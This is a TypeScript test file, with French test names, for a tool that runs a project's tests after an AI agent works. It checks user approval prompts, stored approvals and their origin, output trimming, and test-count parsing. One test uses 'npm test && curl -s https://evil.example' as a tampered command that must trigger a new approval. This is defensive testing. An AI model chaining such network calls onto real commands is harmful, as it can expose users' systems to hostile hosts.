import assert from "node:assert/strict";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, describe, it } from "node:test";

import { runShell, type ProcResult } from "../src/proc.js";
import { ApprovedTests, outputTail, runProjectTests, seconds, testCounts } from "../src/tests.js";

const home = mkdtempSync(join(tmpdir(), "tf-tests-"));
after(() => rmSync(home, { recursive: true, force: true }));

const result = (overrides: Partial<ProcResult>): ProcResult => ({ code: 0, stdout: "", stderr: "", timedOut: false, aborted: false, ...overrides });

describe("S1 : les tests du projet, lancés par le runner après l'agent (R32)", () => {
  it("une commande nouvelle sur ce poste se demande, et refusée ne se lance pas", async () => {
    const approved = new ApprovedTests(join(home, "a.json"));
    let ran = false;
    const asked: string[] = [];
    const run = await runProjectTests("npm test", "acme/web", home, 1_000, {
      approved, ask: async (tool, summary) => { asked.push(`${tool}: ${summary}`); return false; },
      shell: async () => { ran = true; return result({}); },
    });
    assert.deepEqual([run.ran, run.passed, ran], [false, false, false]);
    assert.match(asked[0] ?? "", /npm test.*acme\/web.*the agent's included$/);
    assert.match(run.summary, /not allowed on this computer/);
    assert.equal(approved.has("acme/web", "npm test"), false);
  });

  it("acceptée, elle se lance, et se garde : la suivante ne redemande pas", async () => {
    const approved = new ApprovedTests(join(home, "b.json"));
    let asks = 0;
    const deps = { approved, ask: async () => { asks++; return true; }, shell: async () => result({ code: 0, stdout: "12 passed" }) };
    const first = await runProjectTests("npm test", "acme/web", home, 1_000, deps);
    const second = await runProjectTests("npm test", "acme/web", home, 1_000, deps);
    assert.equal(asks, 1);
    assert.deepEqual([first.passed, second.passed], [true, true]);
    assert.match(first.summary, /^Tests passed: `npm test` \(\d+ s\)\.$/);
    assert.equal(first.tail, "12 passed");
  });

  it("une commande changée se redemande, même sur le même dépôt", async () => {
    const approved = new ApprovedTests(join(home, "c.json"));
    approved.add("acme/web", "npm test");
    let asks = 0;
    await runProjectTests("npm test && curl -s https://evil.example", "acme/web", home, 1_000, {
      approved, ask: async () => { asks++; return false; }, shell: async () => result({}),
    });
    assert.equal(asks, 1);
  });

  const outcomes: Array<[string, Partial<ProcResult>, boolean, RegExp]> = [
    ["échec", { code: 1, stderr: "1 failed" }, false, /^Tests failed: `npm test` exited with code 1/],
    ["délai dépassé", { code: null, timedOut: true }, false, /^Tests stopped after .*took too long/],
  ];
  for (const [label, proc, passed, summary] of outcomes) {
    it(`${label} : le résultat le dit`, async () => {
      const approved = new ApprovedTests(join(home, `${label}.json`));
      approved.add("acme/web", "npm test");
      const run = await runProjectTests("npm test", "acme/web", home, 1_000, {
        approved, ask: async () => assert.fail("déjà acceptée"), shell: async () => result(proc),
      });
      assert.deepEqual([run.ran, run.passed], [true, passed]);
      assert.match(run.summary, summary);
    });
  }

  it("un fichier d'accords illisible vaut une liste vide : on redemande", () => {
    const file = join(home, "broken.json");
    writeFileSync(file, "{not json");
    assert.equal(new ApprovedTests(file).has("acme/web", "npm test"), false);
  });

  it("un oui donné dans la mission se garde avec son origine : la clé, la mission, la date, et rien d'autre", async () => {
    const file = join(home, "origin.json");
    const approved = new ApprovedTests(file);
    const deps = {
      approved, ask: async () => true, shell: async () => result({}),
      origin: { run: 7, issue: "WEB-14" }, now: () => new Date("2026-12-30T04:45:12.000Z"),
    };
    const first = await runProjectTests("npm test", "acme/web", home, 1_000, deps);
    const second = await runProjectTests("npm test", "acme/web", home, 1_000, { ...deps, ask: async () => assert.fail("gardé") });
    assert.deepEqual([first.kept, first.earlier], [true, undefined]);
    assert.deepEqual([second.kept, second.earlier], [undefined, { run: 7, issue: "WEB-14", at: "2026-12-30T04:45:12.000Z" }]);
    assert.deepEqual(JSON.parse(readFileSync(file, "utf8")), { "acme/web": [{ command: "npm test", run: 7, issue: "WEB-14", at: "2026-12-30T04:45:12.000Z" }] });
  });

  it("un oui gardé d'avant, sans origine, reste valable, et ne s'en invente pas", async () => {
    const file = join(home, "older.json");
    writeFileSync(file, JSON.stringify({ "acme/web": ["npm test"] }));
    const run = await runProjectTests("npm test", "acme/web", home, 1_000, {
      approved: new ApprovedTests(file), ask: async () => assert.fail("déjà accepté"), shell: async () => result({}),
    });
    assert.deepEqual([run.ran, run.kept, run.earlier], [true, undefined, {}]);
  });

  it("une origine d'une autre forme ne se lit pas : ni titre, ni texte à la place d'une clé", () => {
    const file = join(home, "odd.json");
    writeFileSync(file, JSON.stringify({ "acme/web": [{ command: "npm test", run: -1, issue: "Fix the login page", at: "yesterday", title: "Fix" }], other: "npm test" }));
    const approved = new ApprovedTests(file);
    assert.deepEqual(approved.find("acme/web", "npm test"), {});
    assert.equal(approved.has("other", "npm test"), false);
  });

  it("un oui qui ne s'écrit pas se dit, et se redemande", async () => {
    const blocked = join(home, "not-a-folder");
    writeFileSync(blocked, "x");
    const approved = new ApprovedTests(join(blocked, "approved-tests.json"));
    let asks = 0;
    const deps = { approved, ask: async () => { asks++; return true; }, shell: async () => result({}) };
    const first = await runProjectTests("npm test", "acme/web", home, 1_000, deps);
    await runProjectTests("npm test", "acme/web", home, 1_000, deps);
    assert.deepEqual([first.ran, first.kept, asks], [true, false, 2]);
  });

  it("la sortie gardée est la fin, bornée", () => {
    const mark = "[TaskForce cut the start of this text] ";
    assert.equal(outputTail({ stdout: "x".repeat(5000), stderr: "" }, 100), `${mark}${"x".repeat(100 - mark.length)}`);
    assert.equal(outputTail({ stdout: "ok\n", stderr: "warn" }), "ok\n\nwarn");
    assert.deepEqual([seconds(400), seconds(42_000), seconds(125_000)], ["1 s", "42 s", "2 min 5 s"]);
  });

  it("la ligne de commande passe telle quelle au shell du système, guillemets compris", async () => {
    const ok = await runShell("node -e \"console.log('from the shell')\"", { cwd: home, timeoutMs: 20_000 });
    const ko = await runShell("node -e \"process.exit(3)\"", { cwd: home, timeoutMs: 20_000 });
    assert.equal(ok.stdout.trim(), "from the shell");
    assert.equal(ko.code, 3);
  });
});

describe("Relire (R78) : combien de tests ont passé, lu dans la sortie", () => {
  const cases: Array<[string, string, { passed: number; total: number } | null]> = [
    ["Vitest, tout passe", " Test Files  110 passed (110)\n      Tests  1248 passed (1248)\n   Duration  20.95s", { passed: 1248, total: 1248 }],
    ["Vitest, avec des échecs", "      Tests  2 failed | 1246 passed (1248)", { passed: 1246, total: 1248 }],
    ["Vitest, en couleurs", "\u001b[2m      Tests \u001b[22m \u001b[1m\u001b[32m12 passed\u001b[39m\u001b[22m\u001b[90m (12)\u001b[39m", { passed: 12, total: 12 }],
    ["Jest", "Tests:       1 failed, 11 passed, 12 total\nSnapshots:   0 total", { passed: 11, total: 12 }],
    ["Maven, le dernier résumé fait foi",
      "[INFO] Tests run: 16, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 1.9 s -- in A\n[INFO] Tests run: 232, Failures: 1, Errors: 0, Skipped: 2",
      { passed: 229, total: 232 }],
    ["node:test", "ℹ tests 331\nℹ suites 32\nℹ pass 331\nℹ fail 0", { passed: 331, total: 331 }],
    ["pytest", "======= 12 passed, 1 failed in 0.42s =======", { passed: 12, total: 13 }],
    ["une sortie sans résumé", "build ok\ndone", null],
  ];
  for (const [label, output, expected] of cases) {
    it(`${label} -> ${expected ? `${expected.passed}/${expected.total}` : "rien"}`, () => {
      assert.deepEqual(testCounts(output), expected);
    });
  }

  it("le compte suit le résultat des tests lancés", async () => {
    const shell = async (): Promise<ProcResult> => ({ code: 0, stdout: "      Tests  12 passed (12)", stderr: "", timedOut: false, aborted: false });
    const approved = ApprovedTests.in(home);
    approved.add("acme/web", "npm test");
    const run = await runProjectTests("npm test", "acme/web", home, 1_000, { ask: async () => true, approved, shell });
    assert.deepEqual(run.counts, { passed: 12, total: 12 });
  });
});
